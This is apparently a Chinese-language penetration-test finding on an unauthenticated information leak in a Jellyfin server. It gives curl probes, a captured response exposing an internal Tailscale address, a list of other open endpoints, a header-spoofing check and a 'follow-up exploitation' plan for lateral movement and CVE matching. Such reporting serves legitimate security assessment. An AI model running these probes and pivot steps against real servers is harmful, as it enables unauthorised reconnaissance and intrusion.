# Jellyfin /System/Info/Public 未认证信息泄露（含内网 overlay 地址）

## 前置条件
- 8096/tcp 可达；零凭据、零 Cookie
- curl 必须 `--noproxy '*'` 直连（走代理会改写响应或 TLS EOF）

## 复现步骤

### 1) 主判据
```bash
curl -sS --noproxy '*' -D info.hdr -o info.json "http://<IP>:8096/System/Info/Public"
cat info.json
```
期望 200 + `application/json`，字段：`LocalAddress` / `ServerName` / `Version` / `ProductName` / `Id` / `StartupWizardCompleted`。

本例响应（213B）：
```json
{"LocalAddress":"http://100.88.117.55:8096","ServerName":"newelegant","Version":"10.10.6",
 "ProductName":"Jellyfin Server","OperatingSystem":"","Id":"370d06630ebe4053bb344abda0ab9d9f","StartupWizardCompleted":true}
```

### 2) 判读 LocalAddress 的价值
把 IP 落到 `100.64.0.0/10`（CGNAT / Tailscale）即私有 overlay 地址 —— 这是横向阶段可直接使用的精确跳板坐标，比任何域名都硬。若是公网 NAT 出口地址则价值有限。

### 3) 同版本形态的其余未鉴权端点（用于扩大指纹面）
| 路径 | 本例结果 |
|---|---|
| /QuickConnect/Enabled | 200 `"true"` |
| /Users/Public | 200 `[]` |
| /Branding/Configuration | 200 `{"SplashscreenEnabled":false}` |
| /System/Ping | 200 `"Jellyfin Server"` |
| /health | 200 `Healthy` |

### 4) 必须做：影响边界阴性对照（避免误报"整站无鉴权"）
以下全部应 401 空 body：
```
/Items  /Users  /System/Configuration  /System/Logs  /Plugins
/ScheduledTasks  /DisplayPreferences/home  /Localization/Options  /Users/ForgotPassword
```
并额外验证头伪造无效：
```bash
curl -sS --noproxy '*' -D - "http://<IP>:8096/Items?Limit=1" -H 'X-Forwarded-For: 127.0.0.1'
```
本例仍 401 → 说明 X-Forwarded-For 不能绕过鉴权。

### 5) 版本线索（仅列嫌疑，不可当结论）
10.10.6 落在 CVE-2026-35033（<10.11.7，`/Videos/{id}/stream` 的 StreamOptions 解析导致任意文件读）影响区间；但该链需要**合法 itemId**。用随机 GUID 打 `/Videos/{guid}/stream` → 404 `"Error processing request."`，无合法 id 即无法验证，禁止写成"已可利用"。

## 失败时的常见原因
- 未加 `--noproxy '*'`：代理改写/中断 → 假阴性。
- 8096 被前置反代只放首页：`/System/Info/Public` 返回 HTML 登录页即说明被拦，换端口或直连源站复测。
- 与 `/Users/Public` 的 `[]` 混淆：空数组是"公开用户列表为空"，不等于接口未鉴权成功。
- 用 `/System/Info`（无 Public）探测：该端点要管理员 token，必然 401，别拿它判死。

## 后续利用
1. 用 LocalAddress + ServerName 作为横向跳板坐标（Tailscale/CGNAT 段通常与公网隔离，需先有立足点）；
2. 用 Version 精确匹配该版本区间内的未修复 CVE，但每条都必须拿到所需前置（如合法 itemId）再定性。